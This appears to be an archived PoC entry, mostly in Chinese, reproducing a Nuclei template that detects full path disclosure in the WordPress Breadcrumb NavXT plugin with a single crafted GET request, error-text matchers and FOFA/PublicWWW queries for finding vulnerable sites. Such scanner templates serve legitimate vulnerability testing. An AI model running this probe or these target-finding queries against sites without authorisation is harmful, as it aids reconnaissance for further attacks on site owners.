---
title: 'wp-breadcrumb-navxt-fpd: WordPress Breadcrumb NavXT - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Breadcrumb NavXT
published: '2026-01-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-breadcrumb-navxt-fpd.yaml
biupoc_url: https://poc.biu.life/ti/fR5tGt9FbCKI2vlPaVumf9vwkJBikGvNrES6QKjX_rx1Yzp7qyHlMGxR5v5Fb3eSIv41-G1dR552hhShJIvfsrm0tXzFjJ8u7DS4cT2UwPcNU8F2ovzEUNZpog
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-breadcrumb-navxt-fpd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://cve.imfht.com/poc_detail/3e1d1a15995a0020269eec1ca67708c4d1f13320
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-breadcrumb-navxt-information-disclosure-6-1-0/
- https://wpscan.com/plugin/breadcrumb-navxt/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/breadcrumb-navxt/breadcrumb-navxt-610-sensitive-data-exposure
---

# wp-breadcrumb-navxt-fpd: WordPress Breadcrumb NavXT - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fR5tGt9FbCKI2vlPaVumf9vwkJBikGvNrES6QKjX_rx1Yzp7qyHlMGxR5v5Fb3eSIv41-G1dR552hhShJIvfsrm0tXzFjJ8u7DS4cT2UwPcNU8F2ovzEUNZpog) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Breadcrumb NavXT
- **收录日期**：2026-01-24
- **PoC 状态**：Public

## 描述

The Breadcrumb NavXT plugin for WordPress was detected to be vulnerable to Full Path Disclosure, allowing unauthenticated attackers to obtain the full application path that could aid other attacks when combined with another vulnerability.

## PoC

```yaml
id: wp-breadcrumb-navxt-fpd

info:
  name: WordPress Breadcrumb NavXT - Full Path Disclosure
  author: theamanrawat
  severity: low
  description: |
    The Breadcrumb NavXT plugin for WordPress was detected to be vulnerable to Full Path Disclosure, allowing unauthenticated attackers to obtain the full application path that could aid other attacks when combined with another vulnerability.
  reference:
    - https://wordpress.org/plugins/breadcrumb-navxt/
  metadata:
    max-request: 1
    verified: false
    publicwww-query: "/wp-content/plugins/breadcrumb-navxt/"
    fofa-query: body="/wp-content/plugins/breadcrumb-navxt/"
  tags: wordpress,wp,wp-plugin,fpd,breadcrumb-navxt,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/breadcrumb-navxt/breadcrumb-navxt.php"

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error:") || contains_all(body, "Warning:", "failed to open stream")'
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "breadcrumb-navxt")'
        condition: and
# digest: 4a0a00473045022100ca1c1cf44a0579a45a32abc5d4e5b1234bbf41bf19e712f965cdb3189d0c5d2a0220728636022131f91e968aedb47a4ec8cf4c111b68687637aa1ce1813b71fe6785:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-breadcrumb-navxt-fpd-wordpress-breadcrumb-navxt-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-breadcrumb-navxt-fpd-wordpress-breadcrumb-navxt-full-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-breadcrumb-navxt-fpd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://cve.imfht.com/poc_detail/3e1d1a15995a0020269eec1ca67708c4d1f13320
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-breadcrumb-navxt-information-disclosure-6-1-0/
- https://wpscan.com/plugin/breadcrumb-navxt/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/breadcrumb-navxt/breadcrumb-navxt-610-sensitive-data-exposure
